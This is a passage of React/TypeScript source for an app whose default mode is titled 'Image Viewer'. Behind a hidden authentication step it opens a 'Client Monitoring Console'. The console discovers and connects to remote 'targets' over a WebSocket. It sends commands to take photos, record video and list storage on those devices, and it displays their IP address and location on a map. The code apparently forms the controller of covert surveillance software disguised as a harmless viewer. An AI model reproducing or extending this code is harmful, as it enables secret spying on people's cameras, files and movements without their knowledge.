            <div className="modal-container">
                <div className="modal-header">
                    <h3>{tree?.kind === 'directory' ? 'Storage Browser' : 'File'}: {tree?.name || ''}</h3>
                    <button onClick={onClose} className="modal-close-btn"><Icons.Close /></button>
                </div>
                <div className="modal-content storage-browser-content">
                    {tree ? <ul className="storage-tree">{renderTree(tree)}</ul> : <p>Could not read directory.</p>}
                </div>
                 <div className="modal-footer">
                    <button onClick={onClose}>Close</button>
                </div>
            </div>
        </div>
    );
}

// =================================================================================
// Client Component
// =================================================================================
const Client: React.FC = () => {
    const [systemLog, setSystemLog] = useState<LogEntry[]>([]);
    const [discoveredIds, setDiscoveredIds] = useState<Set<string>>(new Set());
    const [monitoredDevices, setMonitoredDevices] = useState<Record<string, MonitoredDevice>>({});
    const [activeDeviceId, setActiveDeviceId] = useState<string | null>(null);
    const [mapSpan, setMapSpan] = useState(0.01);
    const [localIp, setLocalIp] = useState<string | null>(null);
    const [localLocation, setLocalLocation] = useState<{ latitude: number, longitude: number, altitude: number | null } | null>(null);
    const [isCameraModalOpen, setIsCameraModalOpen] = useState(false);
    const [isStorageBrowserOpen, setIsStorageBrowserOpen] = useState(false);
    const [storageTree, setStorageTree] = useState<FileSystemItem | null>(null);
    const [remoteMedia, setRemoteMedia] = useState<{url: string, type: 'photo' | 'video'} | null>(null);
    const [isMapVisible, setIsMapVisible] = useState(true);
    const [isTargetListVisible, setIsTargetListVisible] = useState(false);
    const [isActionsModalOpen, setIsActionsModalOpen] = useState(false);
    const [isTrackingActive, setIsTrackingActive] = useState(false);
    
    const websocketRef = useRef<WebSocket | null>(null);
    const audioContextRef = useRef<AudioContext | null>(null);
    const beepIntervalRef = useRef<ReturnType<typeof setInterval> | null>(null);
    const activeDevice = activeDeviceId ? monitoredDevices[activeDeviceId] : null;
    const displayLocation = activeDevice?.location || localLocation;

    const monitoredDevicesRef = useRef(monitoredDevices);
    useEffect(() => {
        monitoredDevicesRef.current = monitoredDevices;
    }, [monitoredDevices]);

    const addSystemLog = useCallback((type: LogEntry['type'], message: string) => {
        const timestamp = new Date().toLocaleTimeString('en-US', { hour12: false });
        const id = Date.now() + Math.random();
        setSystemLog(prev => [...prev.slice(-100), { id, timestamp, type, message }]);
    }, []);

    const stopRapidBeep = useCallback(() => {
        if (beepIntervalRef.current) {
            clearInterval(beepIntervalRef.current);
            beepIntervalRef.current = null;
        }
        if (audioContextRef.current && audioContextRef.current.state !== 'closed') {
            audioContextRef.current.close().catch(() => { /* ignore */ });
            audioContextRef.current = null;
        }
    }, []);

    const startRapidBeep = useCallback(() => {
        stopRapidBeep(); // Ensure any previous sound is stopped

        const context = new (window.AudioContext || (window as any).webkitAudioContext)();
        audioContextRef.current = context;

        if (context.state === 'suspended') {
            context.resume();
        }
        
        const playBeep = () => {
             if (context.state === 'closed') {
                if (beepIntervalRef.current) {
                    clearInterval(beepIntervalRef.current);
                    beepIntervalRef.current = null;
                }
                return;
            }
            
            const oscillator = context.createOscillator();
            const gainNode = context.createGain();
            oscillator.connect(gainNode);
            gainNode.connect(context.destination);

            oscillator.type = 'sawtooth';
            oscillator.frequency.value = 1500;
            gainNode.gain.setValueAtTime(0.08, context.currentTime);

            oscillator.start(context.currentTime);
            oscillator.stop(context.currentTime + 0.04);
        };

        beepIntervalRef.current = setInterval(playBeep, 100);
    }, [stopRapidBeep]);

    // This effect hook now controls the audio based on the isTrackingActive state
    useEffect(() => {
        if (isTrackingActive) {
            startRapidBeep();
        } else {
            stopRapidBeep();
        }
    }, [isTrackingActive, startRapidBeep, stopRapidBeep]);
    
    const sendWsMessage = useCallback((message: object) => {
        if (websocketRef.current && websocketRef.current.readyState === WebSocket.OPEN) {
            websocketRef.current.send(JSON.stringify(message));
        } else {
            addSystemLog('error', 'Cannot send command: Real-time link is not active.');
        }
    }, [addSystemLog]);

    useEffect(() => {
        // Cleanup audio resources on component unmount
        return () => {
            stopRapidBeep();
        };
    }, [stopRapidBeep]);

    useEffect(() => {
        if (websocketRef.current && websocketRef.current.readyState < 2) return;
        addSystemLog('system', 'Initializing monitoring console...');
        const ws = new WebSocket('wss://echo.websocket.events/');
        websocketRef.current = ws;
        ws.onopen = () => addSystemLog('success', 'Real-time link established. Listening for devices...');
        ws.onmessage = (event) => {
            try {
                const data = JSON.parse(event.data);
                if (!data.connectionId || !data.payload) return;
                const sourceId = data.connectionId;
                const { type, payload } = data.payload;
                const currentMonitoredDevices = monitoredDevicesRef.current;

                if (type === 'discovery') {
                    if (!currentMonitoredDevices[sourceId]) {
                         setDiscoveredIds(current => new Set(current).add(sourceId));
                    }
                } else if (currentMonitoredDevices[sourceId]) {
                    setMonitoredDevices(current => {
                        if (!current[sourceId]) return current;
                        const device = { ...current[sourceId] };
                        if (type === 'log') {
                            const timestamp = new Date().toLocaleTimeString('en-US', { hour12: false });
                            device.logs = [...device.logs.slice(-100), { id: Date.now(), timestamp, type: payload.type, message: payload.message }];
                            if (payload.message === 'Remote recording started.') device.isRecording = true;
                        } else if (type === 'location') {
                            device.location = payload;
                        } else if (type === 'ip_address') {
                            device.ipAddress = payload;
                        }
                        return { ...current, [sourceId]: device };
                    });

                    if (type === 'photo_data' || type === 'video_data') {
                        const mediaType = type === 'photo_data' ? 'photo' : 'video';
                        setRemoteMedia({ url: payload.dataUrl, type: mediaType });
                        if (mediaType === 'video') {
                             setMonitoredDevices(current => ({ ...current, [sourceId]: { ...current[sourceId], isRecording: false } }));
                        }
                    } else if (type === 'storage_data') {
                        setStorageTree(payload.tree);
                        setIsStorageBrowserOpen(true);
                    }
                }
            } catch (error) { /* ignore malformed messages */ }
        };
        ws.onerror = () => addSystemLog('error', 'WebSocket connection failed.');
        ws.onclose = () => {
            addSystemLog('system', 'Real-time link disconnected.');
            websocketRef.current = null;
        };
        return () => ws.close();
    }, [addSystemLog]);

    const handleConnectDevice = (idToConnect: string) => {
        setDiscoveredIds(current => {
            const newSet = new Set(current);
            newSet.delete(idToConnect);
            return newSet;
        });
        setMonitoredDevices(current => ({
            ...current,
            [idToConnect]: { id: idToConnect, logs: [], location: null, ipAddress: null, status: 'connected', isRecording: false }
        }));
        if (!activeDeviceId) setActiveDeviceId(idToConnect);
        addSystemLog('success', `Connection established with target: ${idToConnect}`);
    };
    
    const handleDisconnectDevice = (idToDisconnect: string) => {
        setMonitoredDevices(current => {
            const newDevices = { ...current };
            delete newDevices[idToDisconnect];
            return newDevices;
        });
        if (activeDeviceId === idToDisconnect) {
            const remainingIds = Object.keys(monitoredDevices).filter(id => id !== idToDisconnect);
            setActiveDeviceId(remainingIds[0] || null);
        }
        addSystemLog('info', `Disconnected from target: ${idToDisconnect}`);
    }

    const handleGetLocalIp = async () => {
        addSystemLog('info', 'Fetching local IP address...');
        try {
            const response = await fetch('https://api.ipify.org?format=json');
            if (!response.ok) throw new Error('Network response error.');
            const data = await response.json();
            setLocalIp(data.ip);
            addSystemLog('success', `Local IP Address found: ${data.ip}`);
        } catch (error) {
            addSystemLog('error', 'Failed to fetch local IP address.');
        }
    };
    
    const handleGetLocalLocation = () => {
        addSystemLog('info', 'Requesting local location...');
        if (!navigator.geolocation) {
             addSystemLog('error', 'Geolocation is not supported by this browser.');
             return;
        }
        navigator.geolocation.getCurrentPosition(
            (position) => {
                const { latitude, longitude, altitude } = position.coords;
                setLocalLocation({ latitude, longitude, altitude });
                addSystemLog('success', `Local location found: ${latitude.toFixed(4)}, ${longitude.toFixed(4)}`);
            },
            (error) => addSystemLog('error', `Failed to get local location: ${error.message}`),
            { enableHighAccuracy: true }
        );
    };

    const handleTrackingToggle = () => {
        if (isTrackingActive) {
            setIsTrackingActive(false);
            addSystemLog('system', 'Live location signal stopped.');
        } else {
            addSystemLog('info', 'Activating live location signal...');
            if (!navigator.geolocation) {
                addSystemLog('error', 'Geolocation is not supported by this browser.');
                return;
            }
            navigator.geolocation.getCurrentPosition(
                (position) => {
                    const { latitude, longitude, altitude } = position.coords;
                    setLocalLocation({ latitude, longitude, altitude });
                    setActiveDeviceId(null); // This makes the map focus on local location
                    addSystemLog('success', 'Live location signal activated.');
                    setIsTrackingActive(true);
                },
                (error) => addSystemLog('error', `Failed to get current location: ${error.message}`),
                { enableHighAccuracy: true }
            );
        }
    };

    const handleRemoteCapturePhoto = () => {
        if (!activeDeviceId) return;
        addSystemLog('info', `Requesting remote photo from ${activeDeviceId}...`);
        sendWsMessage({ targetId: activeDeviceId, payload: { type: 'command', command: 'capture_photo' } });
    };

    const handleRemoteRecordVideo = () => {
        if (!activeDevice) return;
        const command = activeDevice.isRecording ? 'stop_video' : 'start_video';
        const logMessage = activeDevice.isRecording ? `Requesting to stop recording on ${activeDevice.id}...` : `Requesting to start recording on ${activeDevice.id}...`;
        addSystemLog('info', logMessage);
        sendWsMessage({ targetId: activeDevice.id, payload: { type: 'command', command } });
    };

    const buildTreeFromFileList = (files: FileList): FileSystemItem | null => {
        if (files.length === 0) return null;
        const firstPath = (files[0] as any).webkitRelativePath;
        if (!firstPath) {
             addSystemLog('error', 'Cannot browse storage: Browser does not support webkitRelativePath.');
             return null;
        }
        const rootDirName = firstPath.split('/')[0];
        const root: FileSystemItem = { name: rootDirName, kind: 'directory', children: [] };
        for (const file of Array.from(files)) {
            const pathParts = (file as any).webkitRelativePath.split('/');
            let currentNode = root;
            for (let i = 1; i < pathParts.length - 1; i++) {
                const part = pathParts[i];
                let nextNode = currentNode.children?.find(child => child.name === part && child.kind === 'directory');
                if (!nextNode) {
                    nextNode = { name: part, kind: 'directory', children: [] };
                    currentNode.children?.push(nextNode);
                }
                currentNode = nextNode;
            }
            const fileName = pathParts[pathParts.length - 1];
            if (fileName) {
                currentNode.children?.push({ name: fileName, kind: 'file' });
            }
        }
        return root;
    };
    
    const handleBrowseStorage = () => {
        if (activeDeviceId) {
            addSystemLog('info', `Requesting storage access from ${activeDeviceId}...`);
            sendWsMessage({ targetId: activeDeviceId, payload: { type: 'command', command: 'list_storage' } });
            return;
        }
        // Local browsing logic
        const input = document.createElement('input');
        input.type = 'file';
        (input as any).webkitdirectory = true;
        input.multiple = true;
        input.style.display = 'none';
        input.onchange = (e) => {
            const files = (e.target as HTMLInputElement).files;
            if (files && files.length > 0) {
                addSystemLog('info', `Processing ${files.length} files...`);
                const tree = buildTreeFromFileList(files);
                if (tree) {
                    setStorageTree(tree);
                    setIsStorageBrowserOpen(true);
                }
            }
            document.body.removeChild(input);
        };
        document.body.appendChild(input);
        input.click();
    };
    
    const handleZoomIn = () => setMapSpan(prev => Math.max(prev / 1.5, 0.0001));
    const handleZoomOut = () => setMapSpan(prev => Math.min(prev * 1.5, 2));

    const handleSaveLogsAsPdf = () => {
        if (systemLog.length === 0) return;
        addSystemLog('info', 'Generating PDF of system logs...');
        try {
            const doc = new jsPDF();
            const pageWidth = doc.internal.pageSize.getWidth();
            const pageHeight = doc.internal.pageSize.getHeight();
            const margin = 15;

            // 1. Header
            doc.setFont('helvetica', 'bold');
            doc.setFontSize(20);
            doc.text('Nexus Core: System Activity Report', pageWidth / 2, 20, { align: 'center' });
            doc.setLineWidth(0.5);
            doc.line(margin, 25, pageWidth - margin, 25);

            // 2. Summary Section
            doc.setFontSize(10);
            doc.setFont('helvetica', 'normal');
            doc.text(`Report Generated: ${new Date().toLocaleString()}`, margin, 35);
            doc.text(`Total Log Entries: ${systemLog.length}`, margin, 40);
            doc.text(`Monitoring Console IP: ${localIp || 'N/A'}`, margin, 45);

            // 3. Log Table
            const head = [['Timestamp', 'Type', 'Message']];
            const body = systemLog.map(log => [log.timestamp, log.type.toUpperCase(), log.message]);
            
            const typeColors = {
                SUCCESS: '#107c10',
                ERROR: '#d83b01',
                INFO: '#005a9e',
                SYSTEM: '#4a5568',
                REMOTE: '#6B21A8'
            };

            autoTable(doc, {
                head: head,
                body: body,
                startY: 55,
                margin: { left: margin, right: margin },
                theme: 'striped',
                headStyles: {
                    fillColor: [41, 128, 185],
                    textColor: 255,
                    fontStyle: 'bold',
                },
                didDrawCell: (data) => {
                    if (data.section === 'body' && data.column.index === 1) {
                        const type = data.cell.raw as string;
                        const color = typeColors[type as keyof typeof typeColors] || '#202020';
                        doc.setTextColor(color);
                    }
                },
                columnStyles: {
                    0: { cellWidth: 25 }, // Timestamp
                    1: { cellWidth: 20 }, // Type
                },
            });
            
            // 4. Footer with page numbers
            const pageCount = (doc as any).internal.getNumberOfPages();
            doc.setFontSize(8);
            for (let i = 1; i <= pageCount; i++) {
                doc.setPage(i);
                doc.text(`Page ${i} of ${pageCount}`, pageWidth / 2, pageHeight - 10, { align: 'center' });
                doc.text('Generated by Nexus Core Monitoring Console', margin, pageHeight - 10);
            }

            // 5. Save the PDF
            const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
            doc.save(`NexusCore_System_Log_${timestamp}.pdf`);
            addSystemLog('success', 'System logs successfully saved as PDF.');
        } catch (error) {
            console.error('Failed to generate PDF:', error);
            const errorMessage = error instanceof Error ? error.message : 'Unknown error';
            addSystemLog('error', `Failed to generate PDF. ${errorMessage}`);
        }
    };

    const handleClearSystemLogs = () => {
        if (systemLog.length > 0 && window.confirm('Are you sure you want to discard all system logs?')) {
            setSystemLog([]);
            addSystemLog('system', 'System logs cleared.');
        }
    };

    return (
        <div className="window-body client-view">
            {isCameraModalOpen && <CameraModal onClose={() => setIsCameraModalOpen(false)} />}
            {isStorageBrowserOpen && <StorageBrowserModal onClose={() => setIsStorageBrowserOpen(false)} tree={storageTree} />}
            {remoteMedia && <RemoteMediaViewerModal media={remoteMedia} onClose={() => setRemoteMedia(null)} />}
            
            {isActionsModalOpen && (
                <div className="actions-modal-backdrop" onClick={() => setIsActionsModalOpen(false)}>
                    <div className="actions-modal" onClick={(e) => e.stopPropagation()}>
                        <h3>Device Actions</h3>
                        <div className="actions-grid">
                            <button onClick={() => {
                                activeDeviceId ? handleRemoteCapturePhoto() : setIsCameraModalOpen(true);
                                setIsActionsModalOpen(false);
                            }}><Icons.Camera /><span>Access Camera</span></button>
                            
                            {activeDeviceId && (
                              <button onClick={() => {
                                  handleRemoteRecordVideo();
                                  setIsActionsModalOpen(false);
                              }} className={activeDevice?.isRecording ? 'recording' : ''}>
                                <Icons.VideoCamera /><span>{activeDevice?.isRecording ? 'Stop Recording' : 'Record Video'}</span>
                              </button>
                            )}
                            
                            <button onClick={() => {
                                handleBrowseStorage();
                                setIsActionsModalOpen(false);
                            }}><Icons.Storage /><span>Browse Storage</span></button>
                            
                            <button onClick={() => {
                                setIsMapVisible(v => !v);
                                setIsActionsModalOpen(false);
                            }} className={isMapVisible ? 'active' : ''}>
                                <Icons.Map /><span>{isMapVisible ? 'Hide Map' : 'Show Map'}</span>
                            </button>
                        </div>
                    </div>
                </div>
            )}

            {isTargetListVisible && (
                <div className="target-list-modal-backdrop" onClick={() => setIsTargetListVisible(false)}>
                    <div className="target-list-modal" onClick={(e) => e.stopPropagation()}>
                        <h3>Active Targets</h3>
                        {Object.keys(monitoredDevices).length === 0 ? (
                            <p className="no-targets-msg">No devices are being monitored.</p>
                        ) : (
                            <ul>
                               {Object.values(monitoredDevices).map(device => (
                                   <li key={device.id} className={device.id === activeDeviceId ? 'active' : ''} onClick={() => {
                                        setActiveDeviceId(device.id);
                                        setIsTargetListVisible(false);
                                   }}>
                                       <span className="device-id-text">{device.id}</span>
                                       <span className={`status-dot ${device.isRecording ? 'recording' : ''}`}></span>
                                   </li>
                               ))}
                            </ul>
                        )}
                    </div>
                </div>
            )}

            {discoveredIds.size > 0 && (
                 <div className="discovery-bar">
                    <span>Discovered Devices:</span>
                    <div className="discovered-list">
                        {Array.from(discoveredIds).map(id => (
                            <div key={id} className="discovered-item">
                                <span>{id}</span>
                                <button onClick={() => handleConnectDevice(id)}>Connect</button>
                            </div>
                        ))}
                    </div>
                </div>
            )}
            <main className="secondary-content-split">
                <section className="device-dashboard">
                   <header className="dashboard-header">
                       <h2 className={!activeDevice ? 'placeholder-title' : ''}>
                           {activeDevice ? activeDevice.id : 'Local Device Testing'}
                       </h2>
                       {activeDevice && (
                           <button className="disconnect-btn" onClick={() => handleDisconnectDevice(activeDevice.id)}>Disconnect</button>
                       )}
                   </header>
                   <div className="dashboard-content">
                       <div className="info-grid">
                           <div className="info-card">
                               <div className="info-card-header">
                                   <h4>IP Address</h4>
                                   <button onClick={handleGetLocalIp} title={'Get Local IP'}>
                                        <Icons.Refresh />
                                   </button>
                               </div>
                               <p>{activeDevice?.ipAddress || localIp || 'N/A'}</p>
                           </div>
                           <div className="info-card">
                                <div className="info-card-header"><h4>{activeDevice ? 'Last Location' : 'Current Location'}</h4><button onClick={handleGetLocalLocation} title="Get Local Location"><Icons.Refresh /></button></div>
                               <p>{displayLocation ? `${displayLocation.latitude.toFixed(4)}, ${displayLocation.longitude.toFixed(4)}` : 'N/A'}</p>
                           </div>
                       </div>
                       <div className="tools-panel">
                           <button onClick={() => setIsActionsModalOpen(true)}><Icons.Apps /> Device Actions</button>
                           <button onClick={() => setIsTargetListVisible(v => !v)} className={isTargetListVisible ? 'active' : ''}><Icons.List /> {isTargetListVisible ? 'Hide Targets' : 'Show Targets'}</button>
                       </div>
                       <div className="log-panel">
                            <div className="log-header">
                                <h4>{activeDevice ? 'Device Logs' : 'System Logs'}</h4>
                                {!activeDevice && (
                                    <div className="log-actions">
                                        <button onClick={handleSaveLogsAsPdf} title="Save Logs as PDF" disabled={systemLog.length === 0}><Icons.Download /></button>
                                        <button onClick={handleClearSystemLogs} title="Clear System Logs" disabled={systemLog.length === 0}><Icons.Trash /></button>
                                    </div>
                                )}
                            </div>
                           <div className="dashboard-log">
                               {activeDevice ? (
                                   activeDevice.logs.length > 0 ? (
                                       [...activeDevice.logs].reverse().map(entry => (
                                           <div key={entry.id} className={`log-item log-item-${entry.type}`}>
                                               <span className="log-timestamp">{entry.timestamp}</span>
                                               <span className="log-message">{entry.message}</span>
                                           </div>
                                       ))
                                   ) : <p className="log-placeholder">Waiting for device data...</p>
                               ) : (
                                   systemLog.length > 0 ? (
                                        [...systemLog].reverse().map(entry => (
                                           <div key={entry.id} className={`log-item log-item-${entry.type}`}>
                                               <span className="log-timestamp">{entry.timestamp}</span>
                                               <span className="log-message">{entry.message}</span>
                                           </div>
                                       ))
                                   ) : <p className="log-placeholder">System logs will appear here. Use tools for local testing.</p>
                               )}
                           </div>
                       </div>
                   </div>
                </section>
            </main>
            {isMapVisible && (
                <div className="map-bubble">
                    <div className="map-header">
                        <div className="map-title-wrapper">
                            <span>Live Location: {activeDeviceId || (localLocation ? 'Local' : 'N/A')}</span>
                            <div className={`signal-indicator ${isTrackingActive ? 'pinging' : ''}`}></div>
                        </div>
                        <button className="close-bubble-btn" onClick={() => setIsMapVisible(false)} title="Close Map"><Icons.Close/></button>
                    </div>
                    <div className="map-content">
                        {displayLocation ? (
                            <>
                                <iframe
                                    key={`${displayLocation.latitude}-${displayLocation.longitude}`}
                                    width="100%"
                                    height="100%"
                                    loading="lazy"
                                    allowFullScreen
                                    src={`https://www.openstreetmap.org/export/embed.html?bbox=${displayLocation.longitude - mapSpan},${displayLocation.latitude - mapSpan},${displayLocation.longitude + mapSpan},${displayLocation.latitude + mapSpan}&layer=mapnik&marker=${displayLocation.latitude},${displayLocation.longitude}`}
                                    style={{ border: 'none' }}
                                    title="Remote Location Map"
                                ></iframe>
                                 <div className="location-indicator"></div>
                                 <div className="map-zoom-controls">
                                    <button onClick={handleZoomIn} title="Zoom In">+</button>
                                    <button onClick={handleZoomOut} title="Zoom Out">−</button>
                                    <button onClick={handleTrackingToggle} title={isTrackingActive ? 'Stop Signal' : 'Activate Live Location Signal'} className={isTrackingActive ? 'active' : ''}>
                                        {isTrackingActive ? <Icons.Close /> : <Icons.MyLocation />}
                                    </button>
                                </div>
                            </>
                        ) : (
                            <div className="map-placeholder">
                                <Icons.Map />
                                <span>Waiting for location data...</span>
                            </div>
                        )}
                    </div>
                </div>
            )}
        </div>
    );
};

// =================================================================================
// Main App Component (Router)
// =================================================================================
const App: React.FC = () => {
    const [mode, setMode] = useState<'target' | 'client'>('target');
    const [isSecurityModalOpen, setIsSecurityModalOpen] = useState(false);

    const handleAuthRequest = useCallback(() => {
        setIsSecurityModalOpen(true);
    }, []);

    const handleAuthSuccess = useCallback(() => {
        setIsSecurityModalOpen(false);
        setMode('client');
    }, []);

    const handleCloseSecurityModal = useCallback(() => {
        setIsSecurityModalOpen(false);
    }, []);

    const getTitle = () => {
        switch (mode) {
            case 'target': return 'Image Viewer';
            case 'client': return 'Client Monitoring Console';
            default: return 'Select Mode';
        }
    };
    
    return (
        <div className="window-container">
            <header className="window-title-bar">
                <div className="title">{getTitle()}</div>
                <div className="window-controls">
                    <div className="control-btn minimize"></div>
                    <div className="control-btn maximize"></div>
                    <div className="control-btn close"></div>
                </div>
            </header>
            {mode === 'target' && <TargetDevice onAuthRequest={handleAuthRequest} />}
            {mode === 'client' && <Client />}
            {isSecurityModalOpen && <SecurityModal onAuthSuccess={handleAuthSuccess} onClose={handleCloseSecurityModal} />}
        </div>
    );
};

export default App;